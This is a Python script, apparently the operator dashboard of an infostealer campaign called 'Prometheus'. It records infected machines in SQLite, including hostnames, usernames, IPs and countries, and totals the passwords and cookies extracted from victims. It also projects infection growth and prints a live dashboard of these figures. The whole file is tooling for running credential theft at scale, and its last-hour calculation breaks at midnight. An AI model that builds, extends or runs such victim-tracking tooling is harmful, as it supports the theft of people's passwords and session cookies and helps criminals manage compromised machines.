#!/usr/bin/env python3
"""
VICTIM ANALYTICS - Track infections and monitor progress
"""
import os
import sys
import json
import sqlite3
import time
from datetime import datetime
from typing import Dict, List, Optional

class Analytics:
    def __init__(self):
        self.db_path = "analytics.db"
        self._init_db()
    
    def _init_db(self):
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('''
            CREATE TABLE IF NOT EXISTS infections (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                bot_id TEXT,
                hostname TEXT,
                username TEXT,
                os TEXT,
                country TEXT,
                ip TEXT,
                first_seen TEXT,
                last_seen TEXT,
                passwords_extracted INTEGER,
                cookies_extracted INTEGER,
                data_size INTEGER
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS daily_stats (
                date TEXT PRIMARY KEY,
                infections INTEGER,
                new_hosts INTEGER,
                passwords INTEGER,
                cookies INTEGER
            )
        ''')
        conn.commit()
        conn.close()
    
    def add_infection(self, data: Dict):
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('''
            INSERT INTO infections 
            (bot_id, hostname, username, os, country, ip, first_seen, last_seen,
             passwords_extracted, cookies_extracted, data_size)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ''', (
            data.get('bot_id', 'unknown'),
            data.get('hostname', 'unknown'),
            data.get('username', 'unknown'),
            data.get('os', 'unknown'),
            data.get('country', 'unknown'),
            data.get('ip', 'unknown'),
            datetime.now().isoformat(),
            datetime.now().isoformat(),
            data.get('passwords', 0),
            data.get('cookies', 0),
            data.get('size', 0)
        ))
        conn.commit()
        conn.close()
    
    def get_stats(self) -> Dict:
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        # Total infections
        c.execute('SELECT COUNT(*) FROM infections')
        total = c.fetchone()[0]
        
        # Unique hosts
        c.execute('SELECT COUNT(DISTINCT hostname) FROM infections')
        unique = c.fetchone()[0]
        
        # Today
        today = datetime.now().strftime('%Y-%m-%d')
        c.execute('SELECT COUNT(*) FROM infections WHERE date(first_seen) = ?', (today,))
        today_count = c.fetchone()[0]
        
        # Last hour
        last_hour = datetime.now().isoformat()
        c.execute('SELECT COUNT(*) FROM infections WHERE last_seen > ?', 
                 (datetime.now().replace(hour=datetime.now().hour-1).isoformat(),))
        last_hour_count = c.fetchone()[0]
        
        # Total passwords
        c.execute('SELECT SUM(passwords_extracted) FROM infections')
        total_passwords = c.fetchone()[0] or 0
        
        # Total cookies
        c.execute('SELECT SUM(cookies_extracted) FROM infections')
        total_cookies = c.fetchone()[0] or 0
        
        conn.close()
        
        return {
            'total_infections': total,
            'unique_hosts': unique,
            'today': today_count,
            'last_hour': last_hour_count,
            'total_passwords': total_passwords,
            'total_cookies': total_cookies,
            'timestamp': datetime.now().isoformat()
        }
    
    def get_projection(self) -> Dict:
        """Get 7-day projection."""
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        
        # Get last 7 days of data
        c.execute('''
            SELECT date(first_seen), COUNT(*) 
            FROM infections 
            WHERE date(first_seen) > date('now', '-7 days')
            GROUP BY date(first_seen)
            ORDER BY date(first_seen)
        ''')
        data = c.fetchall()
        conn.close()
        
        if not data:
            return {
                'daily_average': 0,
                'projection_7d': 0,
                'data': []
            }
        
        daily_totals = [row[1] for row in data]
        avg = sum(daily_totals) / len(daily_totals)
        
        return {
            'daily_average': avg,
            'projection_7d': avg * 7,
            'data': data
        }
    
    def print_dashboard(self):
        """Print real-time dashboard."""
        stats = self.get_stats()
        projection = self.get_projection()
        
        print("\n" + "=" * 60)
        print(f"🔥 PROMETHEUS ANALYTICS DASHBOARD")
        print(f"📅 {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        print("=" * 60)
        print(f"📊 Total Infections:     {stats['total_infections']:,}")
        print(f"🖥️  Unique Hosts:         {stats['unique_hosts']:,}")
        print(f"📈 Today:               +{stats['today']}")
        print(f"⏱️  Last Hour:           +{stats['last_hour']}")
        print("-" * 60)
        print(f"🔑 Passwords Extracted:  {stats['total_passwords']:,}")
        print(f"🍪 Cookies Extracted:    {stats['total_cookies']:,}")
        print("-" * 60)
        print(f"📈 Daily Average:        {projection['daily_average']:.0f}")
        print(f"🎯 7-Day Projection:     {projection['projection_7d']:.0f}")
        print("=" * 60)

def main():
    analytics = Analytics()
    
    # Continuous dashboard
    try:
        while True:
            analytics.print_dashboard()
            time.sleep(30)
            print("\033[2J\033[H")  # Clear screen
    except KeyboardInterrupt:
        print("\nAnalytics stopped")

if __name__ == "__main__":
    main()
